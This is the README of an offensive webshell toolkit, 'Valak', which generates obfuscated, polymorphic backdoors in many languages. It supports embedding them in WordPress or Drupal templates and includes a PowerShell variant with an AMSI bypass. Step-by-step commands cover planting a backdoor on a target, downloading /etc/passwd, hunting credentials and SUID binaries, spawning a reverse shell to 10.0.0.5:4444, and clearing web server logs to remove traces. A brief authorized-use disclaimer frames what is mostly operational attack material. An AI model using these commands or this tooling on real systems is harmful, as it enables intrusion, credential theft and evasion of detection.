# Valak - Professional Multi-Platform Shell Toolkit

A comprehensive Python toolkit for shell generation and interaction supporting **12+ programming languages** and both **HTTP-based web shells** and **TCP-based bind/reverse shells**. Built for security professionals, penetration testers, and system administrators.

## ⚠️ Security Warning

**This tool is intended for authorized security testing and educational purposes only.**

- Only use on systems you own or have explicit permission to test
- Always follow responsible disclosure practices
- Be aware of legal implications in your jurisdiction
- Disable SSL verification (`--no-verify`) only when absolutely necessary

## ✨ Features Overview

### 🎯 Core Capabilities
- **12+ Language Shell Generator**: PHP, ASP.NET, JSP, Python, Node.js, Ruby, Bash, Perl, PowerShell, C, Go, and more
- **Two Shell Types**: HTTP-based web shells + TCP-based bind/reverse shells
- **Two Clients**: `valak.py` (HTTP) + `shellconnect.py` (TCP) - NEW!
- **Multiple HTTP Methods**: GET and POST support
- **Flexible Encoding**: URL-encoding, Base64, or raw command transmission
- **Robust Error Handling**: Automatic retries with exponential backoff
- **SSL/TLS Support**: Certificate verification with option to disable
- **Modular Architecture**: 5 specialized modules with 60+ commands
- **Command Logging**: Save all commands and outputs to file
- **Session Management**: Persistent sessions with connection pooling
- **Interactive TTY**: Full terminal support for bind/reverse shells

### 🌍 Multi-Language Shell Generation (v2.0)
- **Web Shells (6)**: PHP, ASP.NET/ASPX, JSP/Java, Python (Flask), Node.js (Express), Ruby (Sinatra)
- **Script Shells (3)**: Bash, Perl, PowerShell (with AMSI bypass)
- **Compiled Shells (2+)**: C, Go (cross-compile to any platform)
- **Shell Types**: Basic, Stealth, Advanced, Eval, Oneliner, Bind, Reverse, Persistence
- **Platform Coverage**: Apache, Nginx, IIS, Tomcat, Windows, Linux, Mac, BSD, ARM
- **Polymorphic Generation**: Different output each time for signature evasion
- **Password Protection**: MD5/SHA1/SHA256 hashing with authentication
- **Multiple Obfuscation Levels**: 0-3 complexity settings per language
- **Shell Type Variety**: Basic, Stealth, Advanced, Eval, Oneliner, Polymorphic
- **Variable Randomization**: Random parameter names per generation
- **Dead Code Insertion**: Language-specific signature evasion

### 🔨 PHP Shell Generation (8+ shell types)
- **Encoding Options**: Base64, gzip, rot13
- **Template Embedding**: WordPress, Drupal, generic
- **Size Options**: From 75 bytes (one-liner) to 1500 bytes (templates)
- **Execution Methods**: shell_exec, exec, system, passthru, popen with auto-fallback

### 📁 File Operations (15+ commands)
- Upload/download files with automatic encoding
- Directory listing and file search
- Archive creation (tar, zip, gzip)
- Permission management (chmod, chown)
- File operations (cp, mv, rm, grep, find)
- Web downloads (wget, curl)

### 🗄️ SQL Database Management (10+ commands)
- Multi-DBMS support (MySQL, PostgreSQL, SQLite)
- Interactive SQL queries from target
- Database dumps and backups
- SQL credential brute-forcing
- Database enumeration

### 🌐 Network & Pivoting (12+ commands)
- Port scanning from target
- Reverse and bind shell spawning
- HTTP/HTTPS proxy creation
- Network interface enumeration
- DNS lookups and traceroute
- Email sending capabilities

### 🔐 Security Auditing (15+ commands)
- SUID/SGID binary discovery
- Configuration file hunting
- Credential searching
- PHP security auditing
- Kernel exploit suggestions
- SSH key discovery
- Bypass disable_functions

### 🖥️ System Operations (20+ commands)
- Comprehensive system information
- Process management
- Service enumeration
- Package management
- Log manipulation
- User enumeration
- Environment management

## Installation

### Requirements
```bash
pip install -r requirements.txt
```

### Manual Installation
```bash
pip install requests urllib3 rich
```

## Complete Workflow Example

### 1. Generate Backdoor
```bash
## 🚀 Quick Start

### 1. Generate Web Shell

**Multi-Language Generator (NEW):**
```bash
# PHP shell (Apache, Nginx, IIS)
./generate_multi.py 'MySecureP@ss123' shell.php --language php

# ASP.NET shell (IIS, Windows)
./generate_multi.py 'MySecureP@ss123' shell.aspx --language aspx --obfuscation 3

# JSP shell (Tomcat, JBoss)
./generate_multi.py 'MySecureP@ss123' shell.jsp --language jsp

# Python Flask shell (standalone)
./generate_multi.py 'MySecureP@ss123' app.py --language python

# Node.js Express shell (standalone)
./generate_multi.py 'MySecureP@ss123' server.js --language nodejs

# Ruby Sinatra shell (standalone)
./generate_multi.py 'MySecureP@ss123' app.rb --language ruby

# Show all supported languages
./generate_multi.py --show-languages
```

**PHP-Specific Generator (Legacy):**
```bash
./generate.py 'MySecureP@ss123' backdoor.php --type stealth --obfuscation 3

# Output:
# [+] Generated stealth shell with password 'MySecureP@ss123'
# [+] Output: backdoor.php (887 bytes)
# [+] Obfuscation level: 3
# [+] Password parameter: _x9k3jf
# [+] Command parameter: _m2lv8qp
# [+] Usage: valak.py http://target/backdoor.php --param _m2lv8qp
```

### 2. Upload to Target
```bash
# Via FTP, web upload, file inclusion, or existing access
# Example locations:
# - /var/www/html/uploads/backdoor.php
# - /var/www/wordpress/wp-content/uploads/backdoor.php
# - /tmp/backdoor.php
```

### 3. Connect and Verify
```bash
# Connect with discovered parameter
./valak.py http://target.com/uploads/backdoor.php --param _m2lv8qp

# Enter password: MySecureP@ss123
# Connected successfully!

webshell@target $ whoami
www-data

webshell@target $ pwd
/var/www/html/uploads
```

### 4. Use Advanced Features
```bash
# System enumeration
webshell@target $ :sysinfo
webshell@target $ :findsuid /
webshell@target $ :findcreds /var/www

# File operations
webshell@target $ :ls /var/www
webshell@target $ :download /etc/passwd ./passwd.local
webshell@target $ :upload exploit.sh /tmp/exploit.sh

# SQL operations
webshell@target $ :sql mysql "SHOW DATABASES" --user root --password pass123

# Network pivoting
webshell@target $ :portscan 192.168.1.1 --start 1 --end 1000
webshell@target $ :ifconfig

# Privilege escalation research
webshell@target $ :findsuid /
webshell@target $ :findsgid /
webshell@target $ :kernelexploits
```

### 5. Cleanup
```bash
# Remove traces
webshell@target $ :removefromlog backdoor.php
webshell@target $ :clearlog /var/log/apache2/access.log
webshell@target $ :rm /var/www/html/uploads/backdoor.php
webshell@target $ exit

# Local cleanup
rm ~/.remoteshell_history
```

## Quick Start

### Generating Backdoors

```bash
# Generate default stealth shell
./generate.py mypassword shell.php

# Generate with advanced obfuscation
./generate.py mypassword shell.php --type stealth --obfuscation 3

# Generate one-liner (75 bytes)
./generate.py mypassword mini.php --type oneliner

# Generate encoded shell with gzip
./generate.py mypassword encoded.php --type encoded --encoding gzip

# Generate WordPress plugin
./generate.py mypassword wp-plugin.php --type template --template wordpress

# See all options
./generate.py --help
```

**Shell Types**:
- `basic` - Simple password-protected shell (~300 bytes)
- `stealth` - Multiple execution methods, dead code (~900 bytes) [DEFAULT]
- `advanced` - Base64 encoded I/O (~800 bytes)
- `eval` - PHP eval for arbitrary code (~400 bytes)
- `oneliner` - Ultra-compact single line (~75 bytes)
- `encoded` - Fully encoded with base64/gzip/rot13 (~700 bytes)
- `template` - Embedded in WordPress/Drupal template (~1200 bytes)
- `polymorphic` - Random type each generation (~900 bytes)

See [GENERATOR.md](GENERATOR.md) for comprehensive generator documentation.

### Connecting to Shells

```bash
# After generating shell.php, upload it to target
# Then connect:
```bash
# After generating shell.php, upload it to target
# Then connect:

# Interactive mode
./remoteshell.py https://target.com/shell.php --param CMDPARAM
# (Enter password when prompted)

# With logging
./remoteshell.py https://target.com/shell.php --param CMDPARAM --log session.log

# Single command
./remoteshell.py https://target.com/shell.php --param CMDPARAM -c "whoami"

# Module command (upload file)
# In interactive mode:
:upload /local/file.txt /tmp/file.txt
```

**Note**: Replace `CMDPARAM` with the command parameter shown in generator output.

### Module Commands
All module commands start with `:` followed by the command name:

```bash
# File operations
:upload <local> <remote>
:download <remote> <local>
:ls /path
:find /var/www --name "*.php"

# SQL operations
:sql mysql "SHOW DATABASES" --user root --password pass
:sqldump mysql --database mydb --output /tmp/backup.sql

# Network operations
:portscan 192.168.1.1 --start 1 --end 1000
:revshell 10.0.0.5 4444
:ifconfig

# Security audit
:findsuid /
:phpinfo
:findcreds /var/www
:passwd

# System operations
:sysinfo
:ps
:services
```

See [FEATURES.md](FEATURES.md) for complete documentation of all 60+ commands.

## Documentation

- **[README.md](README.md)** - This file, overview and quick start
- **[FEATURES.md](FEATURES.md)** - Complete module command reference (60+ commands)
- **[GENERATOR.md](GENERATOR.md)** - Comprehensive shell generator documentation
- **[QUICKREF.md](QUICKREF.md)** - Quick reference cheat sheet
- **[IMPLEMENTATION_SUMMARY.md](IMPLEMENTATION_SUMMARY.md)** - Technical implementation details

## Command-Line Options

### Required Arguments
- `endpoint` - Target webshell URL (must start with http:// or https://)

### HTTP Configuration
- `-m, --method {GET,POST}` - HTTP method (default: GET)
- `-p, --param NAME` - Parameter name for commands (default: 0)
- `-e, --encoding {url,base64,raw}` - Command encoding strategy (default: url)
- `-t, --timeout SECONDS` - Request timeout in seconds (default: 30)
- `--no-verify` - Disable SSL certificate verification
- `-r, --retries NUM` - Maximum retry attempts (default: 3)

### Authentication and Headers
- `-a, --auth USER:PASS` - HTTP Basic authentication
- `-H, --header "Key: Value"` - Custom header (can be used multiple times)
- `--proxy URL` - Proxy URL (e.g., http://127.0.0.1:8080)

### Execution Modes
- `-c, --command CMD` - Execute single command and exit
- `-s, --script FILE` - Execute commands from file (one per line)
- `--no-pwd` - Don't display working directory in prompt

### Logging
- `-v, --verbose` - Enable verbose debug logging
- `-q, --quiet` - Suppress informational messages
- `-l, --log FILE` - Log all commands and outputs to file

## Module System

Valak uses a modular architecture with specialized modules:

- **FileModule** - File transfer and management
- **SQLModule** - Database operations
- **NetworkModule** - Network pivoting and scanning
- **AuditModule** - Security enumeration
- **SystemModule** - System administration

### Using Modules

All module commands start with `:` in interactive mode:

```bash
# Get help
:help

# File operations
:upload /path/local.txt /tmp/remote.txt
:download /etc/passwd ./passwd.txt

# SQL queries
:sql mysql "SELECT * FROM users" --user root --password toor --database mydb

# Network scanning
:portscan 192.168.1.1 --start 1 --end 1000

# Security audit
:findsuid /
:findcreds /var/www
```

See [FEATURES.md](FEATURES.md) for complete module documentation.

## Interactive Commands

While in interactive mode:
- `exit` or `quit` - Close the session
- `Ctrl+C` - Interrupt current input (session continues)
- `Ctrl+D` - End session (EOF)
- Arrow keys - Navigate command history (if readline available)

## Architecture

### Class Structure
```
ValakClient
├── __init__()          # Initialize with config and create session
├── encode_command()    # Apply encoding strategy to commands
├── execute_command()   # Send HTTP request and handle response
├── get_working_directory()  # Retrieve remote pwd
├── run_interactive()   # Interactive REPL loop
├── run_command()       # Single command execution
└── run_script()        # Batch command execution
```

### Error Handling
The client handles these error scenarios gracefully:
- **Network Errors**: Timeouts, connection refused, DNS failures
- **HTTP Errors**: 4xx and 5xx responses with status codes
- **Encoding Errors**: Non-UTF8 responses with fallback decoding
- **Validation Errors**: Invalid URLs, methods, or encodings

### Session Management
- Uses `requests.Session()` for connection pooling
- Automatic retry with exponential backoff on transient failures
- Configurable timeout prevents hanging connections
- Proper cleanup on exit

## Testing

Run the comprehensive test suite:
```bash
# Run all tests
python -m pytest test_valak.py -v

# Run with coverage
python -m pytest test_valak.py --cov=valak --cov-report=html

# Run specific test class
python -m pytest test_valak.py::TestValakClient -v

# Or use unittest
python -m unittest test_valak.py
```

## Command History

Command history is automatically saved to `~/.valak_history` when readline is available.

### History Features
- Persistent across sessions
- Up to 1000 commands stored
- Arrow key navigation (↑/↓)
- Ctrl+R for reverse search (platform dependent)

### Disable History
To disable history, remove readline:
```bash
# Or set PYTHONSTARTUP to empty
export PYTHONSTARTUP=""
```

## Troubleshooting

### SSL Certificate Errors
```bash
# If you see SSL verification errors, you can:
# 1. Fix the certificate chain (recommended)
# 2. Use --no-verify (insecure)
python valak.py https://target.com/shell.php --no-verify
```

### Connection Timeouts
```bash
# Increase timeout for slow connections
python valak.py https://target.com/shell.php --timeout 90
```

### Command Encoding Issues
```bash
# If commands with special characters fail, try base64
python valak.py https://target.com/shell.php --encoding base64

# Or raw if the webshell expects unencoded input
python valak.py https://target.com/shell.php --encoding raw
```

### Debugging
```bash
# Enable verbose logging to see all HTTP requests
python remoteshell.py https://target.com/shell.php --verbose

# Combine with a proxy to inspect traffic
python remoteshell.py https://target.com/shell.php \
    --verbose \
    --proxy http://127.0.0.1:8080
```

## Security Best Practices

1. **Always use HTTPS** when possible to encrypt traffic
2. **Verify SSL certificates** (avoid `--no-verify` in production)
3. **Use Base64 encoding** to avoid command injection in logs
4. **Route through proxies** for additional anonymity
5. **Clear history** after sensitive operations:
   ```bash
   rm ~/.remoteshell_history
   ```
6. **Use strong authentication** when available
7. **Test in isolated environments** first
8. **Clean up deployed shells** after assessments
9. **Use unique passwords** for each shell
10. **Document all shells** deployed during engagements

## Multi-Language Guide

For comprehensive documentation on the multi-language shell generator, including:
- Platform-specific deployment instructions
- Language-specific features and limitations
- Detection methods for blue teams
- Advanced usage examples
- Troubleshooting guides

See **[MULTI_LANGUAGE_GUIDE.md](MULTI_LANGUAGE_GUIDE.md)** for complete details.

## Comparison to Original

| Feature | Original | Enhanced |
|---------|----------|----------|
| Argument parsing | Manual `argv` | argparse with validation |
| HTTP methods | GET only | GET and POST |
| Encoding | None | URL, Base64, Raw |
| Error handling | Generic try/except | Specific exceptions with retry |
| Timeouts | None | Configurable with default |
| SSL verification | Not configurable | Configurable with warnings |
| Authentication | None | Basic auth + custom headers |
| Command history | None | Readline integration |
| Non-interactive | None | Single command + script modes |
| Logging | Print statements | Python logging with levels |
| Testing | None | Comprehensive unit tests |
| Documentation | None | Full README with examples |

## License

This tool is provided for educational and authorized testing purposes only. Use responsibly.

## Contributing

Contributions welcome! The modular architecture makes it easy to add new features.

### Adding a New Module Command

1. Add method to appropriate module in `modules/`
2. Add command handler in `handleModuleCommand()` in `remoteshell.py`
3. Update help text in `getModuleHelp()`
4. Document in `FEATURES.md`

### Planned Features
- [x] Shell generator with obfuscation
- [x] Polymorphic shell generation
- [x] Multiple encoding strategies
- [x] Template embedding (WordPress, Drupal)
- [x] Interactive SQL console mode
- [x] Session save/load
- [x] Tab completion for modules
- [x] HTTP/SOCKS proxy server mode
- [x] File editing with local editor
- [x] Encrypted communication
- [x] Multi-target management
- [x] Custom obfuscation plugins

---

**Version: 2.0.0** | **License: GPL-3.0**

**Remember: With great power comes great responsibility. Always obtain proper authorization before testing.**
